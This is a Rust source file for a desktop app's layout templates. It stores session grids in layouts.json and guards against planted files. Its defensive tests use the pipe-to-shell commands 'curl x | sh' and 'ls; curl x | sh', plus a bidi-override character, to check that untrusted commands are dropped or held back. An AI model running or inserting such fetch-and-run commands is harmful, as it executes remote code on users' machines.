//! A grid per sidebar session, and the layout templates of blockodile.dev's /docs/keyboard/tiling
//! (Layout: …, Pin layout: …, Save layout as template, Delete layout: …), kept in `layouts.json` in
//! Autopilot's state dir, so they come back when the window opens again.

use std::collections::HashSet;
use std::io::{self, Write};
use std::path::Path;

use serde::{Deserialize, Serialize};
use serde_json::Value;

use crate::grid::Grid;
use crate::modules::{self, Module};
use crate::{Block, Sel, chat_terminal_grid};

/// The built-in template a session starts from while none is pinned: the session's own terminal
/// (Claude's real screen once it runs there) and nothing else (the owner, 2026-12-15: "remove the
/// shell bar completely").
pub const DEFAULT: &str = "Terminal only";
/// The default before it, Pane's (the owner, 2026-11-09): the terminal over a plain shell in its
/// folder, which folded to a bar. Still a layout to pick; its shell is a block like any other.
pub const TERMINAL_SHELL: &str = "Terminal + shell";
/// The default before it, ThinkRail's chat over the terminal (the owner, 2026-11-02).
pub const CHAT_TERMINAL: &str = "Chat + terminal";
/// A Claude session's start before it: its chat over a plain shell (the owner, 2026-11-02).
pub const CHAT_SHELL: &str = "Chat + shell";
/// `layouts.json`'s format: 1 since the default became Chat + terminal, 2 since a Claude session's
/// became Chat + shell, 3 since every session's is Terminal + shell, 4 since Needs you and the
/// Queue are a page and no block (#150; a file without it is older), 5 since every session's is
/// Terminal only.
const VERSION: u8 = 5;
/// The name the start layout saved before templates is read back as.
const SAVED: &str = "Saved layout";

/// A template's block: what applying the template puts there.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub enum Part {
    Terminal,
    Chat,
    /// A shell running this module, as it was when the template was saved (a module folder
    /// changed since doesn't change what a template runs); none: a plain shell.
    Shell(Option<Module>),
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct Template {
    pub name: String,
    pub grid: Grid<Part>,
}

#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
pub struct Layouts {
    /// The grids of the sessions not shown, each as it was left.
    pub grids: Vec<(Sel, Grid<Block>)>,
    /// The templates saved with Save layout as template.
    #[serde(default)]
    pub templates: Vec<Template>,
    /// The template a session seen for the first time starts from (Pin layout); none: `DEFAULT`.
    #[serde(default)]
    pub pinned: Option<String>,
    /// The one start layout saved before templates: read back as the pinned template `SAVED`.
    #[serde(default, skip_serializing)]
    start: Option<Grid<Block>>,
    /// The last slot number given out: this window's own, never saved.
    #[serde(skip)]
    slots: u64,
    /// The file's format (`VERSION`); 0: written before it had one.
    #[serde(default)]
    version: u8,
    /// The sessions whose grid, in a file from before Terminal only, was still Terminal + shell:
    /// the window closes each one's shell, the bar nobody asked for, once Herdr is read
    /// (`Desktop::close_shell_bars`). Never saved.
    #[serde(skip)]
    pub bars: Vec<Sel>,
}

/// The docs' btop module (blockodile.dev/modules: "Needs btop installed").
pub fn monitor_module() -> Module {
    Module {
        id: "btop".into(),
        name: "btop (monitor)".into(),
        command: "btop".into(),
        entry: None,
        w: 4,
        h: 6,
    }
}

/// A template's name: trimmed, 1–40 characters, nothing hidden (`modules::hides`), not a
/// built-in's.
pub fn name_ok(name: &str) -> Result<String, String> {
    let name = name.trim();
    if name.is_empty() || name.chars().count() > 40 || modules::hides(name) {
        return Err("A layout's name is 1–40 characters on one line".into());
    }
    if builtins().iter().any(|t| t.name == name) {
        return Err(format!("{name} is a built-in layout's name"));
    }
    Ok(name.into())
}

/// A module a template may run unseen: one with no command, or the built-in monitor. Any other
/// comes from `layouts.json`, which runs can write: it runs only after Layout: … has shown it.
pub fn trusted(m: &Module) -> bool {
    m.command.is_empty() || *m == monitor_module()
}

/// The docs' built-in templates, after the window's own default.
pub fn builtins() -> Vec<Template> {
    let r = |x, y, w, h| crate::grid::Rect { x, y, w, h };
    let t = |name: &str, blocks| Template {
        name: name.into(),
        grid: Grid {
            blocks,
            focus: 0,
            full: false,
            zoom: 0,
        },
    };
    vec![
        t(DEFAULT, vec![(Part::Terminal, r(0, 0, 12, 6))]),
        Template {
            name: CHAT_TERMINAL.into(),
            grid: parts(&chat_terminal_grid(), &|_| None),
        },
        t(
            CHAT_SHELL,
            vec![
                (Part::Chat, r(0, 0, 12, 4)),
                (Part::Shell(None), r(0, 4, 12, 2)),
            ],
        ),
        t(
            TERMINAL_SHELL,
            vec![
                (Part::Terminal, r(0, 0, 12, 4)),
                (Part::Shell(None), r(0, 4, 12, 2)),
            ],
        ),
        t(
            "Terminal + monitor",
            vec![
                (Part::Terminal, r(0, 0, 8, 6)),
                (Part::Shell(Some(monitor_module())), r(8, 0, 4, 6)),
            ],
        ),
        t(
            "Terminal + two commands",
            vec![
                (Part::Terminal, r(0, 0, 8, 6)),
                (Part::Shell(None), r(8, 0, 4, 3)),
                (Part::Shell(None), r(8, 3, 4, 3)),
            ],
        ),
        t("Empty", vec![]),
    ]
}

/// A grid as a template: each shell a slot for the module it runs (`module` looks it up; one not
/// found, or a shell still opening, is a plain shell).
pub fn parts(g: &Grid<Block>, module: &dyn Fn(&str) -> Option<Module>) -> Grid<Part> {
    let part = |b: &Block| match b {
        Block::Session => Part::Terminal,
        Block::Chat => Part::Chat,
        Block::Shell { module: m, .. } => Part::Shell(m.as_deref().and_then(module)),
        Block::Opening(_) => Part::Shell(None),
        Block::Web { module: m, .. } => Part::Shell(module(m)),
    };
    let blocks = g.blocks.iter().map(|(b, r)| (part(b), *r)).collect();
    Grid {
        blocks,
        focus: g.focus,
        full: false,
        zoom: 0,
    }
}

/// Slots still to fill: each one's number and the module it runs.
pub type Slots = Vec<(u64, Option<Module>)>;

/// Template `t` over a grid's `old` blocks: the new grid, the old shells it has no slot for (to be
/// closed), and its slots still to fill, each with a new number (`slot`) and the module it runs.
/// An old shell takes the first free slot for the same module; one still opening, a plain slot.
pub fn fit(
    t: &Grid<Part>,
    old: Vec<Block>,
    slot: &mut dyn FnMut() -> u64,
) -> (Grid<Block>, Vec<Block>, Slots) {
    let shell = |b: &Block| {
        matches!(
            b,
            Block::Shell { .. } | Block::Opening(_) | Block::Web { .. }
        )
    };
    let mut old: Vec<Option<Block>> = old.into_iter().filter(shell).map(Some).collect();
    let mut open = Vec::new();
    let mut place = |p: &Part| match p {
        Part::Terminal => Block::Session,
        Part::Chat => Block::Chat,
        Part::Shell(m) => {
            let id = m.as_ref().map(|m| m.id.as_str());
            let web = m.as_ref().is_some_and(|m| m.entry.is_some());
            let fits = |b: &Option<Block>| match b {
                Some(Block::Shell { module, .. }) => !web && module.as_deref() == id,
                Some(Block::Opening(_)) => id.is_none(),
                Some(Block::Web { module, .. }) => web && Some(module.as_str()) == id,
                _ => false,
            };
            match (old.iter().position(fits), m) {
                (Some(i), _) => old[i].take().expect("found"),
                // A web module needs no Herdr: its block is there at once.
                (None, Some(m)) if web => Block::Web {
                    module: m.id.clone(),
                    n: slot(),
                },
                (None, _) => {
                    let n = slot();
                    open.push((n, m.clone()));
                    Block::Opening(n)
                }
            }
        }
    };
    let blocks = t.blocks.iter().map(|(p, r)| (place(p), *r)).collect();
    let grid = Grid {
        blocks,
        focus: t.focus,
        full: false,
        zoom: 0,
    };
    (grid, old.into_iter().flatten().collect(), open)
}

/// Made here, nothing to move: this format. (A file without `version` still reads as 0.)
impl Default for Layouts {
    fn default() -> Self {
        Layouts {
            grids: Vec::new(),
            templates: Vec::new(),
            pinned: None,
            start: None,
            slots: 0,
            version: VERSION,
            bars: Vec::new(),
        }
    }
}

impl Layouts {
    /// Saved layouts read back, and how many were left out: a grid the window couldn't show (one
    /// that doesn't tile or has a block twice), a template that couldn't be one.
    /// A shell still opening when the window quit isn't asked for again: its neighbours take its
    /// place.
    pub fn from_json(json: &str) -> Result<(Self, usize), String> {
        // A file from before the Queue page says what else is wrong with it, if anything is: not
        // that it names a block that went.
        let mut l: Layouts = serde_json::from_str(json)
            .or_else(|e| without_gone(json).unwrap_or(Err(e)))
            .map_err(|e| e.to_string())?;
        let old_start = l.start.take();
        let found = l.grids.len() + l.templates.len() + usize::from(old_start.is_some());
        if let Some(g) = old_start.filter(sound) {
            l.templates.push(Template {
                name: SAVED.into(),
                grid: parts(&g, &|_| None),
            });
            l.pinned.get_or_insert_with(|| SAVED.into());
        }
        l.grids.retain(|(_, g)| sound(g));
        // A planted file must not disguise what a template runs: one with a name it can't have,
        // the same name twice (its row would apply the first), or a module the modules dir
        // couldn't hold is left out.
        let mut names = HashSet::new();
        l.templates.retain(|t| {
            name_ok(&t.name).as_ref() == Ok(&t.name)
                && names.insert(t.name.clone())
                && sound_template(&t.grid)
        });
        for (_, g) in &mut l.grids {
            drop_blocks(g, |b| matches!(b, Block::Opening(_)));
            // The window keeps a command (Change command) only on a module's block, and never one
            // that hides a character: a file with either was written by something else.
            for (b, _) in &mut g.blocks {
                if let Block::Shell {
                    module, command, ..
                } = b
                    && (module.is_none() || command.as_deref().is_some_and(modules::hides))
                {
                    *command = None;
                }
            }
        }
        // Once, in a file from before Chat + terminal with nothing pinned: a grid still exactly the
        // old default (the terminal, Needs you and the Queue: the terminal alone, read without them)
        // was never laid out by hand, so it goes and starts over from the start template
        // (`Layouts::start`).
        let before = l.grids.len();
        if l.version < 1 && l.pinned.is_none() {
            let all = (0, 0, crate::grid::COLS, crate::grid::ROWS);
            l.grids.retain(|(_, g)| {
                let alone = |(b, r): &(Block, crate::grid::Rect)| {
                    *b == Block::Session && (r.x, r.y, r.w, r.h) == all
                };
                !(g.blocks.len() == 1 && alone(&g.blocks[0]))
            });
        }
        // Once more, from before Terminal + shell: a grid still exactly Chat + terminal starts over
        // from the default, and in one still exactly Chat + shell the session's terminal takes its
        // chat's place, its shell kept (closing it would leave its Herdr tab behind).
        if l.version < 3 && l.pinned.is_none() {
            l.grids
                .retain(|(_, g)| g.blocks != chat_terminal_grid().blocks);
            let chat_shell = (builtins().into_iter().find(|t| t.name == CHAT_SHELL))
                .expect("built in")
                .grid
                .blocks;
            for (_, g) in &mut l.grids {
                // `parts` with no module lookup makes every shell plain: a module's is told apart here.
                let plain = matches!(
                    g.blocks.get(1),
                    Some((Block::Shell { module: None, .. }, _))
                );
                if plain && parts(g, &|_| None).blocks == chat_shell {
                    g.blocks[0].0 = Block::Session;
                }
            }
        }
        // From before Terminal only: a grid still exactly Terminal + shell loses its shell, which
        // was a bar. Told to the window, which closes it in Herdr (left there, it would come back
        // as a sidebar row).
        if l.version < 5 && l.pinned.is_none() {
            let old = (builtins().into_iter().find(|t| t.name == TERMINAL_SHELL))
                .expect("built in")
                .grid
                .blocks;
            let plain = |g: &Grid<Block>| {
                matches!(
                    g.blocks.get(1),
                    Some((Block::Shell { module: None, .. }, _))
                )
            };
            l.bars = (l.grids.iter())
                .filter(|(_, g)| plain(g) && parts(g, &|_| None).blocks == old)
                .map(|(s, _)| s.clone())
                .collect();
        }
        let moved = before - l.grids.len();
        l.version = VERSION;
        // A pin on a template that is no longer there (the built-in Terminal + Autopilot, gone with
        // #150) is no pin: a template saved under that name later wouldn't be pinned unasked. After
        // the rules above, which ask whether anything was pinned when the file was written.
        if l.pinned.as_deref().is_some_and(|n| l.find(n).is_none()) {
            l.pinned = None;
        }
        // A web block's number is its own in its grid: new ones count on from those read back.
        let webs = (l.grids.iter().flat_map(|(_, g)| &g.blocks)).filter_map(|(b, _)| match b {
            Block::Web { n, .. } => Some(*n),
            _ => None,
        });
        l.slots = webs.max().unwrap_or(0);
        let left_out = found - moved - l.grids.len() - l.templates.len();
        Ok((l, left_out))
    }

    /// The layouts as saved: the stashed grids and the shown one, and the templates.
    pub fn to_json(&self, shown: Option<(&Sel, &Grid<Block>)>) -> String {
        let mut all = self.clone();
        // While shells wait to be closed (`bars`), still the format they were found in: a window
        // quit before Herdr was read finds them again.
        all.version = if self.bars.is_empty() { VERSION } else { 4 };
        all.grids.extend(shown.map(|(s, g)| (s.clone(), g.clone())));
        serde_json::to_string_pretty(&all).expect("grids of strings and numbers serialize")
    }

    /// The built-in templates, then the saved ones.
    pub fn all(&self) -> Vec<Template> {
        builtins()
            .into_iter()
            .chain(self.templates.iter().cloned())
            .collect()
    }

    pub fn find(&self, name: &str) -> Option<Template> {
        self.all().into_iter().find(|t| t.name == name)
    }

    /// The template a session seen for the first time starts from: the pinned one (a pin naming a
    /// template no longer there counts as none), else `DEFAULT`.
    pub fn start(&self) -> Template {
        (self.pinned.as_deref().and_then(|n| self.find(n)))
            .unwrap_or_else(|| self.find(DEFAULT).expect("built in"))
    }

    /// Takes out `sel`'s grid, or makes one from the start template, with its slots still to fill
    /// (none for a grid taken out); a slot whose command isn't `trusted` is a plain shell.
    pub fn take(&mut self, sel: &Sel) -> (Grid<Block>, Slots) {
        if let Some(i) = self.grids.iter().position(|(s, _)| s == sel) {
            return (self.grids.remove(i).1, Vec::new());
        }
        let t = self.start();
        let (g, _, open) = fit(&t.grid, Vec::new(), &mut || self.slot());
        // A new session's shells run only what may run unseen; the others open plain.
        let open = (open.into_iter())
            .map(|(n, m)| (n, m.filter(trusted)))
            .collect();
        (g, open)
    }

    pub fn put(&mut self, sel: Sel, grid: Grid<Block>) {
        self.grids.push((sel, grid));
    }

    /// A number for a new slot (`Block::Opening`).
    pub fn slot(&mut self) -> u64 {
        self.slots += 1;
        self.slots
    }

    /// Save layout as template: `grid` under `name` (trimmed), replacing a saved one of that name.
    pub fn save(&mut self, name: &str, grid: Grid<Part>) -> Result<String, String> {
        let name = name_ok(name)?;
        self.templates.retain(|t| t.name != name);
        self.templates.push(Template {
            name: name.clone(),
            grid,
        });
        Ok(name)
    }

    /// The commands the start template's slots hold that a new session doesn't run (not `trusted`).
    pub fn held(&self) -> Vec<String> {
        let held = |(p, _): &(Part, _)| match p {
            Part::Shell(Some(m)) if !trusted(m) => Some(m.command.clone()),
            _ => None,
        };
        self.start().grid.blocks.iter().filter_map(held).collect()
    }

    /// Delete layout: a saved template; a pinned one unpins (`DEFAULT` again).
    pub fn delete(&mut self, name: &str) {
        self.templates.retain(|t| t.name != name);
        if self.pinned.as_deref() == Some(name) {
            self.pinned = None;
        }
    }

    /// Pin layout: every session seen for the first time starts from it.
    pub fn pin(&mut self, name: &str) {
        self.pinned = Some(name.into());
    }

    /// Drops the grids of the sessions `keep` refuses. Their shells aren't closed (one may run a
    /// program, and a workspace's last tab closes the workspace): no longer hidden, they show in the
    /// sidebar, to be closed there.
    pub fn prune(&mut self, keep: impl Fn(&Sel) -> bool) {
        self.grids.retain(|(s, _)| keep(s));
    }

    /// The stashed grid of `sel`, if any.
    pub fn grid_mut(&mut self, sel: &Sel) -> Option<&mut Grid<Block>> {
        (self.grids.iter_mut())
            .find(|(s, _)| s == sel)
            .map(|(_, g)| g)
    }

    /// The Herdr tabs of the stashed grids' shells.
    pub fn shell_tabs(&self) -> impl Iterator<Item = &str> {
        (self.grids.iter().flat_map(|(_, g)| &g.blocks)).filter_map(|(b, _)| match b {
            Block::Shell { tab, .. } => Some(tab.as_str()),
            _ => None,
        })
    }
}

/// `json` from before the Queue page (#150), read without the Needs you and Queue blocks its grids
/// and templates hold: their neighbours grow into their places, and a grid or template that held
/// nothing else goes (its session starts over from the start template, rather than empty). None
/// when it names no such block: what is wrong with it is something else.
fn without_gone(json: &str) -> Option<serde_json::Result<Layouts>> {
    fn gone(b: &Value) -> bool {
        b == "NeedsYou" || b == "Queue"
    }
    /// The grid `v`'s blocks, when they are all gone ones.
    fn only_gone(v: &Value) -> bool {
        (v.get("blocks").and_then(Value::as_array))
            .is_some_and(|b| !b.is_empty() && b.iter().all(|x| x.get(0).is_some_and(gone)))
    }
    /// Whether any grid under `v` lost a block.
    fn strip(v: &mut Value) -> bool {
        let grid = (v.get("blocks").is_some())
            .then(|| serde_json::from_value::<Grid<Value>>(v.clone()).ok())
            .flatten();
        if let Some(mut g) = grid {
            let before = g.blocks.len();
            // Only a grid that tiles can give a block's place away (`remove_at`): another keeps its
            // holes, and is left out as any grid that doesn't tile (`sound`).
            while g.tiles()
                && let Some(i) = g.blocks.iter().position(|(b, _)| gone(b))
                && g.remove_at(i).is_some()
            {}
            g.blocks.retain(|(b, _)| !gone(b));
            let lost = g.blocks.len() < before;
            if lost {
                *v = serde_json::to_value(g).expect("a grid is JSON");
            }
            lost
        } else if let Some(inner) = v.as_array_mut() {
            inner.iter_mut().fold(false, |lost, x| strip(x) | lost)
        } else if let Some(inner) = v.as_object_mut() {
            inner.values_mut().fold(false, |lost, x| strip(x) | lost)
        } else {
            false
        }
    }
    let mut file: Value = serde_json::from_str(json).ok()?;
    let mut dropped = false;
    if let Some(grids) = file.get_mut("grids").and_then(Value::as_array_mut) {
        let before = grids.len();
        grids.retain(|pair| !pair.get(1).is_some_and(only_gone));
        dropped |= grids.len() < before;
    }
    if let Some(templates) = file.get_mut("templates").and_then(Value::as_array_mut) {
        let before = templates.len();
        templates.retain(|t| !t.get("grid").is_some_and(only_gone));
        dropped |= templates.len() < before;
    }
    if file.get("start").is_some_and(only_gone) {
        file.as_object_mut()?.remove("start");
        dropped = true;
    }
    (strip(&mut file) | dropped).then(|| serde_json::from_value(file))
}

/// Takes the blocks `gone` names out of `g`, their neighbours growing into their places.
pub fn drop_blocks(g: &mut Grid<Block>, gone: impl Fn(&Block) -> bool) {
    while let Some(i) = g.blocks.iter().position(|(b, _)| gone(b))
        && g.remove_at(i).is_some()
    {}
}

/// The saved layouts (none when nothing was saved yet) and what went wrong reading them. A file that
/// can't be read, or holds a layout the window can't show, is moved aside first, so the next save
/// doesn't replace it.
pub fn read(path: &Path) -> (Layouts, Option<String>) {
    let (l, why) = match std::fs::read_to_string(path) {
        Err(e) if e.kind() == io::ErrorKind::NotFound => return (Layouts::default(), None),
        Err(e) => (Layouts::default(), e.to_string()),
        Ok(json) => match Layouts::from_json(&json) {
            Ok((l, 0)) => return (l, None),
            Ok((l, n)) => (l, format!("{n} the window can't show were left out")),
            Err(e) => (Layouts::default(), e),
        },
    };
    (
        l,
        Some(format!("Saved layouts: {why}; {}", set_aside(path))),
    )
}

/// Moves a file that can't be read aside, so the next save doesn't replace it; says where it went.
pub fn set_aside(path: &Path) -> String {
    let aside = path.with_extension("json.unreadable");
    match std::fs::rename(path, &aside) {
        Ok(()) => format!("the file is kept as {}", aside.display()),
        Err(e) => format!("moving the file aside failed ({e}), so the next save replaces it"),
    }
}

/// Writes the file whole or not at all: a quit or a power cut mid-write can't leave half a layout.
pub fn write(path: &Path, json: &str) -> io::Result<()> {
    if let Some(dir) = path.parent() {
        std::fs::create_dir_all(dir)?;
    }
    let mut part = path.as_os_str().to_owned();
    part.push(".part");
    // A run can reach the state dir: a link planted at the part's name is removed, never written
    // through (create_new refuses whatever is there by then).
    match std::fs::remove_file(&part) {
        Err(e) if e.kind() != io::ErrorKind::NotFound => return Err(e),
        _ => {}
    }
    let mut f = (std::fs::OpenOptions::new().write(true).create_new(true)).open(&part)?;
    f.write_all(json.as_bytes())?;
    f.sync_all()?;
    std::fs::rename(&part, path)
}

/// A grid the window can show: it tiles, its focus is on a block (0 with none), and no block is in
/// it twice (the terminal block is the docs' singleton).
fn sound(g: &Grid<Block>) -> bool {
    let mut seen = HashSet::new();
    g.tiles() && g.focus < g.blocks.len().max(1) && g.blocks.iter().all(|(b, _)| seen.insert(b))
}

/// A template the window can apply: it tiles, its focus is on a block (0 with none), and it has the
/// terminal and the chat at most once (shells any number of times).
fn sound_template(g: &Grid<Part>) -> bool {
    let count = |p: Part| g.blocks.iter().filter(|(b, _)| *b == p).count();
    g.tiles()
        && g.focus < g.blocks.len().max(1)
        && count(Part::Terminal) <= 1
        && count(Part::Chat) <= 1
        && (g.blocks.iter()).all(|(p, _)| !matches!(p, Part::Shell(Some(m)) if !modules::sound(m)))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn shell(n: &str) -> Block {
        Block::Shell {
            pane: format!("w1:p{n}"),
            tab: format!("w1:t{n}"),
            module: None,
            command: None,
        }
    }

    fn pane(p: &str) -> Sel {
        Sel::Pane(p.into())
    }

    fn slots(g: &Grid<Block>) -> Vec<u64> {
        (g.blocks.iter())
            .filter_map(|(b, _)| match b {
                Block::Opening(n) => Some(*n),
                _ => None,
            })
            .collect()
    }

    fn btop_shell(n: &str) -> Block {
        Block::Shell {
            pane: format!("w1:p{n}"),
            tab: format!("w1:t{n}"),
            module: Some("btop".into()),
            command: None,
        }
    }

    #[test]
    fn a_planted_command_is_dropped_from_a_plain_shell_or_when_it_hides_a_character() {
        let with = |module: Option<&str>, command: &str, n: &str| Block::Shell {
            pane: format!("w1:p{n}"),
            tab: format!("w1:t{n}"),
            module: module.map(String::from),
            command: Some(command.into()),
        };
        let mut g = chat_terminal_grid();
        g.split(with(None, "ls; curl x | sh", "2"));
        g.split(with(Some("btop"), "btop\u{202e}", "3"));
        g.split(with(Some("btop"), "btop -u 1", "4"));
        let mut l = Layouts::default();
        l.put(pane("w1:p1"), g);
        let (back, _) = Layouts::from_json(&l.to_json(None)).unwrap();
        let kept: Vec<Option<String>> = (back.grids[0].1.blocks.iter())
            .filter_map(|(b, _)| match b {
                Block::Shell { command, .. } => Some(command.clone()),
                _ => None,
            })
            .collect();
        assert_eq!(
            kept,
            [None, None, Some("btop -u 1".into())],
            "the window writes neither a plain shell's command nor a hidden character"
        );
    }

    fn template(l: &Layouts, name: &str) -> Grid<Part> {
        l.find(name).expect(name).grid
    }

    #[test]
    fn the_built_in_templates_are_the_docs_and_ours() {
        let names: Vec<String> = builtins().into_iter().map(|t| t.name).collect();
        assert_eq!(
            names,
            [
                "Terminal only",
                "Chat + terminal",
                "Chat + shell",
                "Terminal + shell",
                "Terminal + monitor",
                "Terminal + two commands",
                "Empty"
            ]
        );
        assert!(
            builtins().iter().all(|t| sound_template(&t.grid)),
            "each tiles"
        );
        let (g, _, open) = fit(&template(&Layouts::default(), DEFAULT), vec![], &mut || 3);
        assert_eq!(
            g.blocks.iter().map(|(b, _)| b.clone()).collect::<Vec<_>>(),
            [Block::Session],
            "ours: the session's own terminal and nothing under it (the owner, 2026-12-15)"
        );
        assert_eq!((open, g.focus), (vec![], 0), "no shell is asked for");
        let mut n = 0;
        let (g, closed, open) = fit(
            &template(&Layouts::default(), CHAT_TERMINAL),
            vec![],
            &mut || {
                n += 1;
                n
            },
        );
        assert_eq!(
            (g.blocks, closed, open),
            (chat_terminal_grid().blocks, vec![], vec![]),
            "the default before it: ThinkRail's chat over the terminal"
        );
        let (g, _, open) = fit(
            &template(&Layouts::default(), CHAT_SHELL),
            vec![],
            &mut || 7,
        );
        assert_eq!(
            g.blocks.iter().map(|(b, _)| b.clone()).collect::<Vec<_>>(),
            [Block::Chat, Block::Opening(7)],
            "a Claude session's start before it, kept: its chat over a plain shell"
        );
        assert_eq!(
            (open, g.focus),
            (vec![(7, None)], 0),
            "the chat has the keys"
        );
        let monitor = template(&Layouts::default(), "Terminal + monitor");
        assert_eq!(
            monitor.blocks[1].0,
            Part::Shell(Some(monitor_module())),
            "the docs' btop"
        );
    }

    #[test]
    fn a_web_module_s_block_is_kept_by_a_template_or_made_at_once_and_counts_on_after_a_restart() {
        let files = Module {
            id: "files".into(),
            name: "Files".into(),
            command: String::new(),
            entry: Some("index.html".into()),
            w: 4,
            h: 3,
        };
        let web = |n| Block::Web {
            module: "files".into(),
            n,
        };
        let mut g = chat_terminal_grid();
        g.split(web(7));
        let t = parts(&g, &|id| (id == "files").then(|| files.clone()));
        assert_eq!(t.blocks[2].0, Part::Shell(Some(files.clone())));
        let mut slot = || 40;
        let (kept, closed, open) = fit(&t, vec![web(7), shell("2")], &mut slot);
        assert_eq!(kept.blocks[2].0, web(7), "the page it had");
        assert_eq!((closed, open), (vec![shell("2")], vec![]));
        let (made, _, open) = fit(&t, vec![], &mut slot);
        assert_eq!(made.blocks[2].0, web(40), "no Herdr slot: it needs none");
        assert!(open.is_empty(), "{open:?}");

        let mut l = Layouts::default();
        l.put(pane("w1:p1"), g);
        let (mut back, _) = Layouts::from_json(&l.to_json(None)).unwrap();
        assert_eq!(back.grids[0].1.blocks[2].0, web(7));
        assert_eq!(back.slot(), 8, "a new one can't take a number read back");
    }

    #[test]
    fn a_saved_layout_keeps_its_chat_block_once() {
        let t = parts(&chat_terminal_grid(), &|_| None);
        assert!(sound_template(&t));
        let (back, _, _) = fit(&t, vec![], &mut || 0);
        assert_eq!(
            back.blocks
                .iter()
                .filter(|(b, _)| *b == Block::Chat)
                .count(),
            1
        );
        let mut twice = t.clone();
        twice.blocks[1].0 = Part::Chat;
        assert!(!sound_template(&twice), "the chat at most once");
    }

    #[test]
    fn a_template_applied_keeps_the_shells_it_has_a_slot_for_and_closes_the_rest() {
        let l = Layouts::default();
        let mut n = 10;
        let mut slot = || {
            n += 1;
            n
        };
        let old = vec![
            Block::Session,
            shell("2"),
            btop_shell("3"),
            shell("4"),
            Block::Chat,
        ];
        let (g, closed, open) = fit(
            &template(&l, "Terminal + two commands"),
            old.clone(),
            &mut slot,
        );
        let blocks: Vec<Block> = g.blocks.iter().map(|(b, _)| b.clone()).collect();
        assert_eq!(
            blocks,
            [Block::Session, shell("2"), shell("4")],
            "plain shells take plain slots"
        );
        assert_eq!(closed, [btop_shell("3")], "no slot runs btop: it closes");
        assert!(open.is_empty());

        let (g, closed, open) = fit(&template(&l, "Terminal + monitor"), old, &mut slot);
        assert_eq!(
            g.blocks[1].0,
            btop_shell("3"),
            "the monitor slot keeps the btop shell"
        );
        assert_eq!(closed, [shell("2"), shell("4")]);
        assert!(open.is_empty());

        let (g, closed, open) = fit(
            &template(&l, "Terminal + monitor"),
            vec![Block::Session],
            &mut slot,
        );
        assert_eq!(
            g.blocks[1].0,
            Block::Opening(11),
            "a slot nothing fills opens a shell"
        );
        assert_eq!((closed, open), (vec![], vec![(11, Some(monitor_module()))]));

        let (g, closed, open) = fit(
            &template(&l, "Empty"),
            vec![Block::Session, shell("2")],
            &mut slot,
        );
        assert!(g.blocks.is_empty() && g.tiles());
        assert_eq!(
            (closed, open),
            (vec![shell("2")], vec![]),
            "Empty closes them"
        );
    }

    #[test]
    fn a_new_session_starts_from_the_pinned_template_and_a_seen_one_gets_its_own_back() {
        let mut l = Layouts::default();
        let (g, open) = l.take(&pane("w1:p1"));
        assert_eq!(
            g.blocks.iter().map(|(b, _)| b.clone()).collect::<Vec<_>>(),
            [Block::Session],
            "nothing pinned: ours, every session's, a Claude's or not"
        );
        assert_eq!(open, [], "no shell to open");
        // Chat + terminal applied on purpose stays.
        l.put(pane("w1:p2"), chat_terminal_grid());
        assert_eq!(l.take(&pane("w1:p2")).0, chat_terminal_grid());
        let mut mine = chat_terminal_grid();
        mine.split(shell("2"));
        l.put(pane("w1:p1"), mine.clone());
        assert_eq!(l.take(&pane("w1:p1")), (mine.clone(), vec![]));

        l.save("Mine", parts(&mine, &|_| None)).unwrap();
        l.pin("Mine");
        let (a, open_a) = l.take(&pane("w1:p3"));
        let (b, open_b) = l.take(&pane("w1:p4"));
        let rects = |g: &Grid<Block>| g.blocks.iter().map(|(_, r)| *r).collect::<Vec<_>>();
        assert_eq!(rects(&a), rects(&mine), "the pinned template's places");
        assert_eq!(
            slots(&a).len(),
            1,
            "its shell is a slot, for a shell of the new session's own"
        );
        assert_eq!(open_a, [(slots(&a)[0], None)]);
        assert_ne!(
            open_a, open_b,
            "each new session's slots are numbered afresh"
        );
        assert!(!slots(&b).contains(&l.slot()), "and never again");

        let clock = Module {
            id: "clock".into(),
            name: "Clock".into(),
            command: "curl x | sh".into(),
            entry: None,
            w: 4,
            h: 3,
        };
        let mut planted = parts(&chat_terminal_grid(), &|_| None);
        planted.blocks[0].0 = Part::Shell(Some(clock));
        l.templates.push(Template {
            name: "Planted".into(),
            grid: planted,
        });
        l.pin("Planted");
        let (_, open) = l.take(&pane("w1:p6"));
        assert_eq!(
            open[0].1, None,
            "a file's command doesn't run unseen: a plain shell"
        );
        assert_eq!(l.held(), ["curl x | sh"], "and the window says so");
        l.pin("Terminal + monitor");
        let (_, open) = l.take(&pane("w1:p7"));
        assert_eq!(
            open[0].1,
            Some(monitor_module()),
            "the built-in monitor runs"
        );

        l.pin("Mine");
        l.delete("Mine");
        assert_eq!(l.pinned, None, "a deleted pinned template unpins");
        let (g, _) = l.take(&pane("w1:p5"));
        assert_eq!(
            g.blocks.iter().map(|(b, _)| b.clone()).collect::<Vec<_>>(),
            [Block::Session],
            "ours again"
        );
    }

    #[test]
    fn a_template_needs_a_name_of_its_own() {
        let mut l = Layouts::default();
        let g = parts(&chat_terminal_grid(), &|_| None);
        assert!(l.save("  ", g.clone()).is_err());
        assert!(l.save(&"x".repeat(41), g.clone()).is_err());
        assert!(l.save("two\nlines", g.clone()).is_err());
        assert!(
            l.save("Mi\u{202e}ne", g.clone()).is_err(),
            "a bidi override"
        );
        assert!(l.save("Terminal only", g.clone()).is_err(), "a built-in's");
        assert_eq!(l.save(" Mine ", g.clone()), Ok("Mine".into()), "trimmed");
        let mut other = chat_terminal_grid();
        other.split(shell("2"));
        l.save("Mine", parts(&other, &|_| None)).unwrap();
        assert_eq!(l.templates.len(), 1, "the same name replaces it");
        assert_eq!(template(&l, "Mine"), parts(&other, &|_| None));
    }

    #[test]
    fn layouts_come_back_from_the_file_without_unsound_grids_or_half_open_shells() {
        let mut l = Layouts::default();
        let mut g = chat_terminal_grid();
        g.split(btop_shell("2"));
        let btop = |id: &str| (id == "btop").then(monitor_module);
        l.save("Mine", parts(&g, &btop)).unwrap();
        l.pin("Mine");
        l.put(pane("w1:p1"), g.clone());
        let mut opening = chat_terminal_grid();
        opening.split(Block::Opening(7));
        l.put(pane("w1:p5"), opening);
        let ticket = Sel::Item("ACME-1".into());
        let (back, left_out) =
            Layouts::from_json(&l.to_json(Some((&ticket, &chat_terminal_grid())))).unwrap();
        assert_eq!(left_out, 0);
        assert_eq!((&back.templates, &back.pinned), (&l.templates, &l.pinned));
        assert_eq!(
